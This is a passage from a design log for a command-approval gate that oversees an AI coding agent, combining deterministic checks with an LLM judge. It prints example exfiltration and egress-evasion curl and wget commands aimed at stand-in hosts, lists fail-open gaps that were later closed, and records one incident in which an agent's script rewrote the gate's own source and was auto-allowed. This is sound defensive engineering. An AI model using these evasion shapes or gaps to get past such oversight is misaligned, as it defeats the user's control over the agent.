Confirmed resolutions are consulted at the **analysis layer** (one
derivation, deterministic — no LLM), so the manual bar and the dspa gate
agree on a resolved token:

- The raw text of an unbound token is **not a location** — it never joins
  the approval bar (its value is unknown or confirmed). Previously it
  sat in `outsidePaths` as a phantom: it kept `needsPathApproval` true
  even after an in-bar confirmation, so the manual bar re-prompted a
  resolved token forever. Only the marker (unconfirmed) or the confirmed
  dirs are the location authority.
- All confirmed dirs in the manual bar → the token leaves the bar
  entirely (no marker, no raw text) → the command auto-allows like any
  in-bar one.
- Any confirmed dir outside the bar → it is named as a concrete outside
  path: the gate stops `touches paths outside base (…)` carrying
  `confirmedOutside`, and the manual bar's "Always (paths)" grants
  exactly it — one click converges the token (the next run finds it
  in-bar).

The gate's D7 sentinel pass is kept as a defensive twin of the analysis
layer (it resolves any sentinel that reaches the floor).

**Observability — unresolved log.** `.log/unresolved.jsonl` (same toggle
and rotation as the decision log) records each token's fate:
`outcome: prompted | gate-stop | auto-allowed`, the LLM's suggestion, the
user's decision, and whether it was confirmed. Convergence is visible as
the same token flipping from `prompted` to `auto-allowed` across runs.

### D13. Judge path report: the floor cross-check, logged not enforced (2026-08-27)

The question after D12: should every dspa call also have the LLM report
the paths the command touches, cross-checked against the floor? Verdict:
**diagnostic, not enforcement**.

- **The floor is never fed LLM output.** The floor's value is that it is
  deterministic and untrusting. LLM path reports hallucinate (that is
  exactly the D12 cmd2 probe class) — making a report a stop factor
  reintroduces prompt noise and makes the floor probabilistic.
- **The dynamic class is already floor-stopped.** A path the static
  analysis cannot see must be constructed at runtime (`eval`, `$f`,
  `$(…)`); those hit the obscured/sentinel stops before any path question
  arises.
- **The judge already reviews the content-bearing class.** Stage 2 (D2/
  D11) sees the full command and script payload; a path the floor misses
  in there is already judge-visible as a reject/defer (advisory → prompt).

So D13 folds the path report into the **existing stage-2 call** (no new
LLM call) and mines the diff:

- **Stage-2 prompt** asks the judge to additionally report `paths`
  (optional tool-call field): every filesystem path the operation reads,
  writes, creates, or deletes — absolute, as the shell will expand it,
  including paths inside a script payload. A reported path the static
  path list does not cover and the judge cannot explain is a hidden
  effect — deny/defer per the judge's own rules (advisory, as always).
  Stage 1 is unchanged (its prompt is eval-locked).
- **Cross-check** (judge-paths.ts, deterministic code): the report is
  sanitized (sentinels dropped, ~ expanded, relatives resolved against
  cwd, deduped; the sanitizer is uncapped since 3.44.0 — only the stored row
  slices). A path is COVERED by the floor's own
  knowledge — the analysis's paths, the outside list, confirmed
  resolution dirs, the cwd, and the DIRECTORY a dynamic floor path pins
  (`/tmp/snap-x/$e` → `/tmp/snap-x`, 3.44.0) — when it equals a floor path or lies under
  one, or lies under a GLOB floor path. Uncovered = a **floor miss** —
  a path the JUDGE saw that the FLOOR never did (the floor's blind spot;
  the field is named `floorMisses` so the direction survives a raw read
  of the ledger — bare "misses" read as misses of the judge).
- **Logged only** (decision log, final stage-2 verdict — auto-allow and
  fall-through lines alike): `judgePaths` (sanitized report, sliced at the row
  site with `judgePathsMore`) and `floorMisses` (uncapped since 3.44.1 — the
  list is the reason the row exists). Nothing in the gate reads these fields
  back — the runtime decision is untouched. D17: mismatches that RAN
  THROUGH the floor (the gate passed — auto-allow or judge-declined
  prompt; a floor STOP writes no ledger line — the miss never ran
  through, and the prompt's decision line still carries the report) are
  ALSO mirrored to the always-on judge ledger (judge.jsonl) with BOTH
  SIDES on the line: `floorPaths` (the floor's own path set, sentinels
  included, sliced at 8 with `floorPathsMore`) + `judgePaths` + `floorMisses` — the fault (the
  floor's blind spot vs judge reach) is the miner's call. The decision
  log is toggle-gated and version-bound, so the ledger is the durable
  home.
- **View**: `log-inspect.mjs dspa --paths` lists the mismatch entries
  (the summary and `dspa --reasons` count them).

The durable value: a floor-miss line is either a real floor blind spot —
the miss sits in the command text (a static-parser gap — the exact
workflow that produced D7–D12) or at the tracked cd base (an unmodeled
implicit base access) — or judge reach: context knowledge (no fault) or a
hallucination (a reliability datum for the field). Both sides on the line
let the miner tell them apart. The enforcement floor is unchanged; the
only live effect is the judge's own handling of unexplained paths
(deny/defer → prompt), which is advisory like all judge output.

Renamed 2026-09-21: the field was `judgePathMisses` (decisions.jsonl)
/ `misses` (judge.jsonl); pre-rename lines carry the old keys, and
log-inspect.mjs reads both.

Coverage note: pure read-only commands without content never reach the
judge, so their paths are not reported — acceptable, because a read can
only hide a path behind a sentinel/obscured stop, where the floor already
stops.

### D14. Network egress: loopback judgeable, other egress advisory (2026-08-31)

The 2026-08-31 log: 9 network-egress floor stops, 8 of them loopback
Joplin-API probes (`curl http://127.0.0.1:41184/…`) — a local service
cannot exfiltrate off the machine, and the user approves these every
time. Egress was danger-class bare: no LLM review at all, pure click
noise.

- **Loopback carve-out (judgeable).** Egress whose operative first words
  are only curl/wget, whose command text contains ≥1 visible destination,
  and whose destinations are ALL loopback-hosted (127.0.0.0/8, ::1,
  localhost) is no longer a floor stop — the two-stage judge decides on the
  full text. Fail-closed: no destination at all (`curl "$B"` — a bare
  variable proves no locality), a variable host (`http://$HOST/x` — the
  regex still surfaces it as a URL, host "$HOST" is not loopback), a mixed
  list (one external destination poisons it), and every non-URL egress form
  (ssh/scp/nc, git remote subcommands, package fetch, docker/aws/…) keep the
  stop. A destination is read from either form it appears in (2026-10-16):
  a URL, or a scheme-less `host[:port]/path` operand — the proof is the
  HOST, and the scheme adds nothing the host parse lacks, so
  `curl 127.0.0.1:9931/models` is as judgeable as the qualified form (it
  surfaced no URL and hit the stop). The port or path is what separates a
  target from a file operand, so a bare `curl 127.0.0.1` stays unprovable;
  the URL regex keeps a bracketed IPv6 host whole (`[::1]:9931/models`
  counts; it used to truncate at `]`). Reading the host out of both forms is
  only sound if a destination the parse CANNOT read is never silently
  dropped — dropping is fail-OPEN, because the loopback hosts that survive
  still satisfy "every destination is loopback". Three shapes do that, and
  each now forces the stop (`gate/dspa-gate.ts`, `HOSTISH_RE` /
  `OPAQUE_SCHEME_RE`): userinfo (`curl 127.0.0.1@evil.com/x` — curl sends
  that to evil.com), a bare `host:digits` operand (`curl -x evil.com:8080
  http://127.0.0.1/y` — a proxy is off-box egress whatever the URL says),
  and a scheme the URL scan does not know (`socks5://evil.com:1080`,
  `ftp://evil.com/f` alongside a local URL — the last two were live
  fail-opens before this date). `Accept:` (a header value) and `user:pass`
  (a credential) are excluded from the shape test: a port is digits, and a
  trailing colon proves nothing. Values taken from the parent environment
  without appearing as a destination (`curl "$B/notes"`) still prove
  locality by nothing and keep the stop.
- **Amendment (2026-11-22): a flag can re-route, and a cluster can hide.** The
  proof reads destinations and verbs out of the command text, so it holds only
  while the text is what the tool obeys. Two shapes of that trust failed.
  **Routing overrides** — `--proxy`, `--preproxy`, `--noproxy`, `--resolve`,
  `--connect-to`, `--config`/`-K`, `--url`, `--unix-socket`, `--socks4/-5`,
  `--dns-servers`, `--doh-url`, `--input-file`, wget `-i` (a URL **file**) and
  wget `-e` — send the traffic where the command does not say, so "every
  destination is loopback" becomes a claim about a destination the parse never
  saw. `hasEgressRoutingOverride` (`gate/dspa-gate.ts`) matches the attached
  (`-xevil.example:8080`) and separate (`-sx evil.example:8080`) forms and
  reports NO destination set — the floor stop, advisory per D16. Measured
  before/after on the review's 21-command probe: `curl
  --proxy=evil.example:8080 http://127.0.0.1/y`, `curl -xevil.example:8080 …`,
  `curl --resolve=localhost:80:1.2.3.4 http://localhost/y`, `curl
  --connect-to=127.0.0.1:80:evil.example:80 http://127.0.0.1/y`, `curl --url
  http://127.0.0.1/y`, `curl -K cfg.txt http://127.0.0.1/y` and `wget -i
  urls.txt http://127.0.0.1/y` were all JUDGEABLE, presented as local probes;
  all are stops now. `curl -sx evil.example:8080 http://127.0.0.1/y` and `curl
  --unix-socket /var/run/docker.sock http://localhost/containers/json` already
  stopped (the bare `host:digits` shape above), so the amendment takes nothing
  that used to pass. **Clusters** hid verbs the same way: `curlUploadForm`
  matched whole tokens instead of flags, so `curl -sd @data.txt
  https://evil.example/ingest`, `-sT file.txt https://evil.example/put`,
  `-fsSX POST`, `--json`, `wget --method=POST` and `wget --body-data=…` — six
  upload shapes — were read as fetches and sent to the judge; all are stops now.
  The walk is character-by-character against a value-taking-flag table
  (`CURL_NON_UPLOAD_VALUE_SHORT`), so a real fetch (`curl -odata.txt …`, `wget
  -qO- …`) is still a fetch — measured judgeable on both trees. Same date, same
  probe: `isLoopbackHost` strips `@` userinfo before a bracketed host and
  demands a `:port` or path after `]` — `http://[::1]@evil.example/x`,
  `http://[::1]:pass@evil.example/x` and `http://[::1].evil.example/x` were
  judgeable as local, and `http://[::1]:9931/models` still is.
- **Other egress is advisory, not bare.** The remaining egress stops gain
  `advisory: true` — both judge stages run and the verdict renders in the
  fall-through prompt ("— advisory (floor stop stands)"), so the user can
  approve an informed verdict on intended egress (`git push` to a known
  remote, a one-off fetch). The stop stands: egress is never auto-
  allowed. (Superseded by D16: every floor stop — credentials, parse,
  obscured, rm-class — is now advisory too.)
- **Prompt visibility.** The `🚧 DSPA: not auto-allowed — <reason>` line
  now LEADS the fall-through body (it used to trail it — off-screen on
  long prompts, which is why the stop was guessed from latency).

### D15. Script bodies and loop in-lists resolve at the parser (2026-08-31)

D13's path-report mining of the 2026-08-31 log surfaced three command
shapes that stopped at `runtime location unresolvable` (or were only
judge-visible) although the command statically resolves its own locations:

- **Script-body paths join the path set (fail-closed).** Heredoc bodies
  (`python3 << 'EOF' … open('/var/lib/…') … EOF`) and multi-line literal
  args (`node -e '…'`) are opaque to the shell — the script's filesystem
  access was visible only to the judge (the D13 report). Path-like
  literals in those bodies (≥2 segments, `~`/`/` start, word chars; the
  lookbehind + segment count reject URL tails and single-segment noise)
  are extracted and join the static path set like any shell argument:
  fail-closed, SAFE_SYSTEM_PATHS filter and dedup apply. A phantom path in
  a commit-message heredoc prompts — accepted tradeoff: the script may
  touch it.
- **Glob-tail assignments bind to the directory.** `F=/a/b; grep $F/*.js` —
  the `*` in the token's own tail voided the whole binding. A glob never
  matches `/`, so a value with a glob tail is bounded by its prefix:
  `globBaseDir` (`/a/*.js` → `/a`; `*` → the cwd) resolves the ref to the
  directory the glob cannot escape. Applies to quoted values and
  substituted values alike. Strictly unbounded characters are now
  exactly `$`/backtick/brace — brace expansion is several names in one
  value and stays a sentinel.
- **Literal-path loop in-lists name every word.** `for d in ~/.x/a ~/.x/b;
  do ls "$d"; done` — the in-list was opaque (a word could be an
  expansion), so every iteration was a sentinel. When ALL words are pure
  literals (no `$`, backtick, glob `*?[`, or `..` segments), the parser
  mints a `loopList` opaque ref carrying the words; the resolver expands
  each against its own base (tilde → real home, relative → segment base,
  `resolvePathReal` — a symlink-escaping word names its REAL target, still
  outside, never exempt). All inside → inside; any outside → the union of
  those, concrete and grantable. Glob/$/`..` words stay opaque: the
  expansion set is filesystem-dependent.

Effect on the mined shapes: the heredoc `open()` target is floor-visible
from the first run (concrete stop → grantable); `$F/*.js` binds to F's
directory; `for d in …` names every literal dir, so Always-for-dir works
per dir. The unresolvable sentinel now stops only what truly cannot be
resolved.

### D16. Every floor stop is advisory (2026-09-02)

> *Amended by D28 (2026-11-27): every advisory stop still stands and a verdict
> is still advice, but the pre-prompt judge call is now paid only on
> `ADVISORY_JUDGED_STOPS`; the six pure-scope stops prompt bare with `Explain`
> on demand.*
>
> *Amended again by D36 (2026-11-29): that scoping is REPEALED — every
> advisory floor stop pays the blocking stage-1 call before the prompt
> renders. The rule returns to its 2026-09-02 letter; `Explain` is a retry for
> a verdict that failed or never came, never the route to the first one.*

The log's remaining friction: the dev-loop `cp … && npx vitest … ; rm
<scratch>` shape hit the rm carve-out's `dangerous: [Pattern]
rmdir/unlink/mv/cp` stop — or a carve-out failure — and prompted BARE:
no judge verdict at all, just the danger flags. The rule the user set:
in /dspa everything reaches the judge EXCEPT the trivially safe — simple,
read-only, in a permitted dir. Those never prompt at all (policy-level
auto-allows: reads of permitted paths, payload-less commands, user-
granted writes), so judging nothing there costs nothing.

- **Every floor stop carries `advisory: true`.** The advisory flow
  (D10/D14) — both judge stages run, the final verdict renders in the
  fall-through prompt ("— advisory (floor stop stands)"), the stop stands
  (never an auto-allow) — now covers the formerly bare stops: rm
  carve-out failures (glob/variable/computed targets, bare rm, stdin rm,
  cwd-as-target, `--no-preserve-root`, un-cleaned self-writes),
  rm-neighborhood danger (non-rm risk reasons alongside an rm),
  unparseable commands, obscured command positions, credential patterns
  (bash and file), full-filesystem scans, and the tool file/consent gate
  stops (reason reworded: `tool <gate> never auto-allows (session grants
  cover its repetition)`).
- **What still never reaches the judge:** the policy-level auto-allows
  above (no prompt, nothing to advise), and everything under judge
  OFF/invalid — `runJudgeStage` short-circuits, so a bare stop costs no
  latency when the judge is off anyway.
- The D10 "a verdict on `curl evil | sh` is noise" rationale is
  superseded: under /dspa the user ALWAYS sees the prompt (the stop
  stands), and the verdict is input to the allow/deny/grant call — not
  authority over the floor. Cost: two sequential stage calls before the
  prompt renders (the latency the user already pays on egress/scope
  stops).

### D17. dspat runs both stages; always-on judge ledgers (2026-09-02)

Two data holes in the trust decision (D4 is on hold pending exactly this
data):

1. **dspat measured stage 1 alone** — the stateless, context-poor stage.
   dspa acts on the FINAL verdict (stage 2 when it renders), so the shadow
   regime's agreement stats systematically under-report the deployed
   pipeline: intent-shaped ops (local probes, session-scratch rm, dev-loop
   shapes) draw more REJECT/DEFER from stage 1, and every Yes the user
   gives records as an artifact disagreement, not a judgment error. The
   D4 decision would have been biased against the pipeline.
2. **Every judge diagnostic lived in decisions.jsonl** — toggle-gated
   (default OFF) and version-bound (wiped on /reload). Stage
   disagreements, infra failures, and D13 path mismatches were captured
   only in sessions where the log happened to be on. Same for
   unresolved.jsonl: it shared the decision-log toggle, so the parser-
   convergence ledger (the workflow behind D7–D12) was lost in every
   default session.

Decisions:

- **dspat runs BOTH stages, never skipping** — the same cascade order as
  /dspa, but stage 2 runs even on stage-1 approve+low. That cross-check
  is precisely the data /dspa's auto-allow path cannot produce: a v1
  approve+low auto-allow is checked by neither stage 2 nor the user (the
  blind spot — 150 of 177 approvals in the pre-wipe log). Final verdict =
  `v2 ?? v1` — shown in the prompt and recorded in the agreement stats
  against the human's choice. Cost: two sequential model calls per
  prompt (the latency /dspa already pays; /dspat is opt-in measurement).
- **Always-on judge ledger `.log/judge.jsonl`** (`logJudge` — signal
  lines only, never the agreeing majority):
  - `diff` — both stages rendered and stage 2 (session context) is
    STRICTER than stateless stage 1 (on approve or risk — the context-
    reveals-risk signal; a stage-2 loosening is the expected direction for
    a stateless stage 1, not a line): `{ts, mode, model, cmd≤200, s1, s2}`
    in `"approve/low"` form. /dspa (whenever stage 2 ran, incl. the
    Judge-again retry) and /dspat (always).
  - `infra` — a stage produced no verdict: `no-model` / `no-auth` /
    `no-explanation` / `call-failed` (the last is the fail-safe for
    unexpected internal throws — judge() normalizes model-side failures
    into no-explanation). Judge OFF stays silent: a choice, not a
    failure. no-explanation lines carry `detail` — the normalized
    sub-reason ("timeout" / "no-tool-call" / "bad-args: {…}" /
    "call-failed: <msg>"): the rate alone was unactionable (the
    2026-09-03 llama-link session's two stage-2 no-explanation hits were
    undiagnosable after the fact).
  - `paths` — D13 floor mismatches (judge saw dirs the floor never did),
    only when non-empty.
  - Mine with `node tools/log-inspect.mjs judge` (rollups + listing).
- **Toggle split.** `/halter-decision-log` controls decisions.jsonl ONLY.
  unresolved.jsonl and judge.jsonl are always-on (both small: one line
  per unresolved token / per signal, 5 MiB rotation each). Test
  hermeticity moves to per-file env seams (HALTER_UNRESOLVED_LOG, the new
  HALTER_JUDGE_LOG; the vitest worker setup forces all three off).
  - 3.23.0 addendum: the "always-on" ledgers became toggleable, still on
    by default — one shared `/halter-ledger-log` toggle for all three (incl.
    the credential-scan glob-err.jsonl ledger), persisted in the `halter`
    namespace (key `ledgerLog`) like the decision-log toggle. The env seams
    keep priority (hermeticity).

### D18. Write-mode base access: re-based bases face the WRITE bar (2026-09-12)

**Incident.** `cd ~/.pi/agent/extensions/halter && python3 - <<'PYEOF' …
open(p, "w").write(s) …` auto-allowed under /dspa — the heredoc rewrote an
extension source file. The floor passed it: the `cd` re-based the working
directory, `baseAccessPath` flagged the base as an undifferentiated touch,
and the floor's base-access bar is the **READ** bar — `~/.pi` is read-
allowed in config, so the base was not "outside". The dangerous digest
(severity high: script execution + input redirection) is judgeable (D1),
and the judge's system prompt says "judge BEHAVIOR, not location — do not
deny for scope alone" — with no grant state in the packet, the judge had
no scope fact it was allowed to rest on, and missed the write.

**Decision ("similar to the write/edit tool").** A segment that WRITES its
re-based base faces the manual **WRITE** bar — the exact predicate the file
branch applies to writes (`insideManualWriteBar`: session write dirs/
paths + config write paths + project-pi). Stop: `write outside base
(<dir>)`, advisory (D16), `writeOutside` on the gate result.

- **Trigger classes (deterministic — `baseWriteAccess`):**
  1. a bare output-redirect target (`echo x > f`, `cmd >> f`, `cmd 2> f`)
     — the file lands in the base. Resolvable targets and fd references
     (`2>&1`, `>&1`) don't count; input redirects (`<`) read the base.
  2. opaque inline-code execution: an interpreter (script or shell) fed by
     a heredoc or a `-c`/`-e` payload. As of the 2026-10-16 amendment the
     BODY decides: inspected code with no write primitive reads the base, it
     does not write it; anything the floor cannot read is write-capable.
     (It used to be SCOPE, not content — `python3 - <<EOF print(1)` under an
     ungranted base stopped exactly like the incident. See the amendment.)
  3. (D21, 2026-09-13) a write-verb stage — mkdir, mv, cp, touch, tee, ln,
     chmod, chown, chgrp, install; sed only with `-i`/`--in-place` — with
     at least one bare (non-resolvable) target under the re-based base:
     the file lands in the base and the path set sees only the base
     (D20's base flag). Any pipeline stage counts (shared effective cwd:
     `cat x | tee f`); resolvable targets enter the path set themselves.
     git is deliberately absent — subcommand-dependent (status/log don't
     write). 3.56.0 (G3): "which operand does this verb write" is no longer
     spelled out here — the class asks `writeOperandIndices`
     (`analysis/write-roles.ts`), the table the parser and the write bar
     already use, so `rm`, `truncate`, `gzip`, `sort -o` and `perl -i` count
     as base writes and a read-only operand (`cp src /tmp/dst`, whose one
     write lands where the path set already named it) no longer does.
- **Out of scope (stay judgeable / unchanged):** base READS (`cd X && ls`);
  inline code under the SESSION cwd (the working set — bases inside the
  session cwd are skipped, mirroring the file branch, which never stops a
  write into cwd); a bare script FILE (`cd X && python3 fix.py`) — the
  script's content rides fenced in the packet (`findExecutedScripts`), so
  the judge sees exactly what it writes (D19 makes the judge's fresh
  report of that write face the deterministic write bar in the same
  pass). Subshell-internal
  writes are not modeled (`baseAccessPath`'s subshell scan still flags
  their base for the read bar).
- **Precedence:** the read-bar stop (non-read-allowed base) and the D7
  sentinel (unknown base) fire first — the write check adds stops only for
  bases that pass the read bar. Since D21 the write-base set is computed
  before the read-bar stop, so that stop carries `writeOutside` for its
  write bases (merged grant options: read + write in ONE prompt).
- **Grant option (steady state).** The fall-through prompt offers `Allow
  writes: <dir> (session)` — mirroring the D10 Trust option: a session
  write grant (write implies read) for EXACTLY the `writeOutside` dirs,
  deterministic, no LLM call. Root and sentinels are never grantable
  (D9's rule). After the grant, the identical run passes the floor and the
  judge decides — with the facts.
- **Packet hygiene (part B).** The risk line carries severity (`risk
  flags: high — …`); the Operation section reports the re-based base
  whenever one exists. Part B's grant-state rendering (`read: …, write: …`)
  was RETIRED by D21 — it contaminated the verdict: a small judge model
  latched on `write: NOT granted` and denied legitimate bounded writes.
  The packet now carries the base dir only; the verdict weighs affected
  scope only when unreasonable/unsafe (D21).

**Amendment — body evidence (2026-10-16).** Trigger class (2) was literally
`hasHeredoc || hasInlineFlag`: every interpreter under a re-based base was a
write whatever its code did. The 2026-10-16 ledger priced that: 16 of the 51
unique location-floor prompts asserted `write outside base`, and replaying the
ledger through the gate with the body rule left 14 of them not stopping at all
and 2 stopping read-shaped. The one row still ambiguous was
`grep -rn … 2>/dev/null` — my check net keyed on its own discard redirect. No
row that lost a write claim contains a write constructor; 5 rows gained one
(`cat > test/…` under a re-based base — real writes that used to be reported
as a compound location stop). The over-grant was the worse half: the Always-Allow
tier of those prompts offered a session **WRITE** grant (`writeOutside` →
`writeGrantDirs`, and `writeDirs` imply `readDirs`) for commands that only read.

- Write-ness of a body is decided once, in `config/bash-patterns.ts`:
  `codeBodiesWrite(bodies, shell)` / `codeWriteCapable(command, text)` over
  `CODE_WRITE_RES` (open-mode arguments, `write_text`/`writeFileSync`, `os`/
  `shutil` mutations, subprocess/exec, php/ruby primitives, file verbs inside
  strings, path-shaped redirects, `eval`/`exec`, a quoted `'>'` mode), plus a
  stage-verb rule for shell bodies (`sh -c '…'`: a stage whose verb writes, or
  that the allow table has no model for, writes — the write-verb test runs
  first because `isAllowedCommand` is the auto-allow table, not a read set:
  `touch` is on it) and an in-place-flag check (`perl -pi -e`).
- The bodies reach that decision through a new segment field,
  `BashSegment.codeBodies` — each inline `-c`/`-e` program and each heredoc
  body, tagged `opaque` when the shell expanded part of it, when the verb was
  unknown, or when the operand is a variable (`-c "$CODE"`). Absent means the
  caller has no text for it: write-capable. `WRITE_HANDLERS`' interpreter arms
  (the wrapper/`find -exec` risk sites) consult the same evidence.
- The same evidence kills the heredoc false positives: a body mints path tokens
  only when the verb it feeds is an interpreter (or an argv0 that cannot be
  named — no verb, no evidence it is data). `cat > out.ts <<'TS' … TS` is DATA:
  the `/etc/shadow` inside a test fixture is that file's content, not a location
  the command can reach (6 of the 51 prompts).
- D18's incident case is unchanged: `python3 - <<'PYEOF' … open(p,'w') …` under
  an ungranted base still stops on `write outside base`.

### D19. The write bar on the judge's fresh report — same pass (2026-09-12)

The file-script class D18 left judgeable becomes deterministic — but with
**no learned state**. The floor is fed by the LLM in the same pass, first
run included: the stage-2 report already comes out of the pass that makes
the auto-allow decision, so the deterministic bar checks THAT report THERE
— and every later run re-judges the fresh script content (fenced in the
packet), so a changed script re-reports and is judged fresh.

**Why not learned.** Persisting run N's report to stop run N+1 would run a
deterministic stop on non-deterministic input: the data is stale the
moment the script changes, and run 1 — the run that actually needs the
stop — sails through. The report exists in the pass that needs it; use it
there.

**Mechanism.**
- **Report.** The stage-2 judge's path report carries a `writes` field
  (the write/creating/deleting subset of `paths`) — same tolerant
  parsing, stage 1 never asks for it.
- **Check (same pass).** In the /dspa auto-allow flow (fallthrough.ts),
  right after the stage-2 verdict renders and before the auto-allow
  decision, `judgeWriteOutside` (dspa-gate.ts) sanitizes the report and
  faces each write with the manual WRITE bar: a write outside the bar (and
  outside the session cwd — the working set) synthesizes the exact D18
  advisory stop — `write outside base (<dir>)` with the dirs on
  `writeOutside`. No auto-allow; the prompt carries the stage-2 verdict as
  advisory input plus the `Allow writes` grant option. After the grant the
  identical run re-reports the same writes — now inside the bar — and
  auto-allows. The stop tag says `gate:` (the write bar is the floor
  layer); a DECLINED verdict with outside writes carries the same stop +
  option (the LLM's reject words still ride in the log).
- **Escalation.** A file script OUTSIDE the session cwd never auto-allows
  on the stateless pass: stage 1 is eval-locked out of path reports, so
  that class's writes surface only in the stage-2 report
  (hasFileScriptOutsideCwd — token-level, no file read). The intent pass
  runs
  for this class from the first run. Cost: one stage-2 call per such
  execution (the rare class — ls/git/reads stay on the fast path); the
  common trusted-skill scripts resolve to null (trust covers the script
  — the packet carries no content for them) and stay fast.
- **No persistence.** Nothing is learned, keyed, or stored: the store has
  no write-knowledge map, /dspat never vetoes (pure measurement), and a
  session restart changes nothing — the next run re-judges from content.

**Trust decision (deliberate amendment of D13's contract).** D13's rule
"the floor is never fed LLM output" is relaxed for exactly this: a
deterministic bar is applied to the LLM's per-run report. The feed is
per-run, never accumulated — the LLM output never becomes floor knowledge,
only an input to a floor predicate in the same pass. The bar only narrows
auto-allow: a hallucinated write can cause ONE advisory stop the user
dismisses (or grants past), never a false auto-allow. Unreported writes
(no report, no executed script, chained-command gaps) stay with the
judge and the ledger (D13), unchanged.

**What stays judgeable / unchanged:** scripts with an empty or missing
report (read-only scripts, stage-2 infra failure → the existing
fall-through, never an auto-allow); scripts inside the session cwd
(working set — stage 1 fast path, no check); reads (no deterministic bar
acts on them); script content itself (D1 — the floor never interprets
bodies).

### D20. Base access for mixed segments — path-like bare args (2026-09-13)

The D17 ledger found a floor blind spot: the 2026-09-13
`cd <skill-dir> && uv run … python3 scripts/extract.py --source /abs/…`
(the doc-extract shape) wrote a kind-`paths` line — the stage-2 judge
reported the cd base, and the floor's path set never contained it.
D13's attribution rule (a miss in the command text / at the tracked cd
base = the floor's blind spot, not judge reach): **the judge was right;
the floor was under-inclusive.** The op genuinely reads
`scripts/extract.py` from the base.

**Mechanism.** `baseAccessPath`'s path-aware scan early-returned `null`
at the FIRST resolvable target, which made `sawBareArg` dead in any
MIXED segment: one absolute path anywhere in the segment suppressed the
base flag even when a bare name — which under a tracked outside base can
live NOWHERE else — was present
(`cd /var/tmp && cat main.txt /etc/hosts` flagged no base).

**Decision (grill, 2026-09-13).** A bare token containing `/` (a
PATH-LIKE bare arg — `scripts/extract.py`, an embedded flag value
`--output out/file.txt`) forces the base flag even alongside resolvable
targets; bare NO-SLASH args keep the current rule (flag only when NO
resolvable target exists). Why: under a tracked base a path-like bare arg
resolves DEFINITIVELY under the base — the flag is precise on location;
no-slash bare args are ambiguous (`needle` in `rg needle /data` is a
search term, `run` a subcommand, `pandas,openpyxl` a package list).
Accepted false-positive class: slash-bearing non-paths (a `jq '.a/b'`
expression, a grep pattern with `/`) — rare, and the prompt only fires
when the base is OUTSIDE the manual bar, where the user's own `cd` makes
the named dir no surprise. Bases inside the manual bar (cwd, session
grants, config-allowed — `~/.pi` is allowed) are filtered by
getOutsideCwdPaths: the doc-extract workflow stays auto-allow, zero
noise.

**Scope (audited — no hole elsewhere).** Direct segments only. The
subshell variant (subshellBaseAccess) is already conservative (any
path-aware command inside flags the local base, resolvable targets
irrelevant); the write side (baseWriteAccess, D18) continues past
resolvable targets and has no early-return hole.

**Deliberately unchanged.** The D13 cross-check's known set does NOT
count the tracked cd bases: a judge report of a cd target on a segment
that triggers no base access (e.g. `cd X && uv run /abs/elsewhere/s.py`)
keeps writing ledger lines — genuine mining data (the judge infers a
touch the static model does not cover; `uv run` does peek into X for
project files). D4 discipline: data before tightening.

**Result.** The 2026-09-13 line class disappears (the base joins the path
set → the judge's report is covered → no line), and the gate actually
sees the base for approval — conservative: a prompt only for bases
outside the manual bar. Suite 3767.

### D21. Packet: grant state out of the judge's input; write verbs face the write bar (2026-09-13)

**Incident.** D18 part B put grant state in the packet (`effective base:
<dir> — read: granted, write: NOT granted`). The local judge model latched
on `write: NOT granted` and REJECTed legitimate bounded writes:
`cd <corpus> && mkdir -p … && mv … && ls … | wc -l` prompted forever under
/dspa — REJECT advice whose explanation quoted the grant line verbatim —
with no path to grant the write: D18's trigger classes (redirects, opaque
code) don't cover write verbs, so no floor stop ever carried
`writeOutside`, and D19 fires only after the stage-2 APPROVE that the
contaminated verdict prevented. Both examples from the report: this
command, and a NOTES.md append + `git add/commit` under `~/.pi/agent/
skills` (read-allowed, non-write-granted — the D18 stop correctly offered
`Allow writes`; the judge's REJECT advice was the noise).

**Decisions (grill, 2026-09-13).**
- **Packet:** `effectiveBase` is now just the re-based dir (`effective
  base: <dir> (after cd)`). Grant state never reaches the judge: scope is
  enforced by the floor (read bar, D18 write bar, D19), and grants are the
  operator's choice at the prompt, not a verdict input.
- **System prompt:** affected scope is a deny reason only when it is
  UNREASONABLE OR UNSAFE for the operation's purpose (e.g., bulk effects
  far beyond the working set); a bounded effect in an ungranted or
  outside-base directory is not. The judge may still weigh affected dirs —
  never grant state.
- **D18 class 3** (`baseWriteAccess`): a write-verb stage with at least one
  bare (non-resolvable) WRITE operand under a re-based base — the file lands
  in the base and the path set sees only the base (D20's base flag). Which
  operand a verb writes is `writeOperandIndices` (`analysis/write-roles.ts`,
  3.56.0/G3), the same table the parser and the write bar use: rm, truncate,
  gzip, `sort -o`, `perl -i` count; a read-only operand does not
  (`cp src /tmp/dst` writes `/tmp/dst` and reads `src`). Any pipeline stage
  counts (a pipeline shares the effective cwd — `cat x | tee f`); resolvable
  targets enter the path set themselves (read bar / D19 handle them). git is
  deliberately absent — subcommand-dependent (status/log don't write);
  a bare `git commit` rides on the (now clean) judge's verdict. Bases
  inside the session cwd stay the working set (skipped, as before).
- **Merged grant options:** the write-base set is computed BEFORE the
  read-bar stop, so that stop carries `writeOutside` for its write bases →
  the first prompt offers `Always (paths): Read B/*` and `Allow writes: B
  (session)` together, and the reason names both (`touches paths outside
  base (B); writes B`). `Allow writes` grants WRITE (and read — write
  implies read in the store), so one click reaches steady state.
- **Behavior note:** cd-into-cwd-subdir + write (working set) → no floor
  stop at all; once the judge stops misreading grant state, dspa
  auto-allows (manual mode still prompts at the command tier unless
  always-allowed — the modes deliberately differ there).

**Result.** Steady state for the incident command: the read-bar stop with
both options (base outside cwd, no grants) or the D18 write stop (base
read-granted) → `Allow writes: <base>` → the identical run passes the
floor and the (clean-packet) judge auto-allows it. Suite 3784.

### D22. Floor stops stay advisory — stage 2 skipped when stage 1 approved (2026-10-03)

**Incident.** A 2026-10-03 change (`e315cc8`, reverted the same day) made
floor stops BARE — no judge call at all, the verdict only on demand. That
went past the spec: the behaviour is D16 (the judge runs, its verdict
renders in the prompt as advisory input) with ONE delta — when the floor
stops a command that stage 1 already approved, the intent pass adds a
sequential call that never changes the outcome (the stop stands either
way), so it is skipped (2026-09-01: 47/49 dspa prompts were floor stops
paying two sequential judge calls).

**Decisions.**
- **Stage 1 always runs on a floor stop** (D16 unchanged): the stop stands
  — never an auto-allow — and its verdict renders in the prompt (`—
  advisory (floor stop stands)`). *(Scoped by D28, 2026-11-27; un-scoped by
  D36, 2026-11-29 — it holds of every advisory stop again.)*
- **Stage 2 is skipped when stage 1 approved** (the approve, any risk
  tier): the prompt carries the stage-1 verdict. When stage 1 denied or
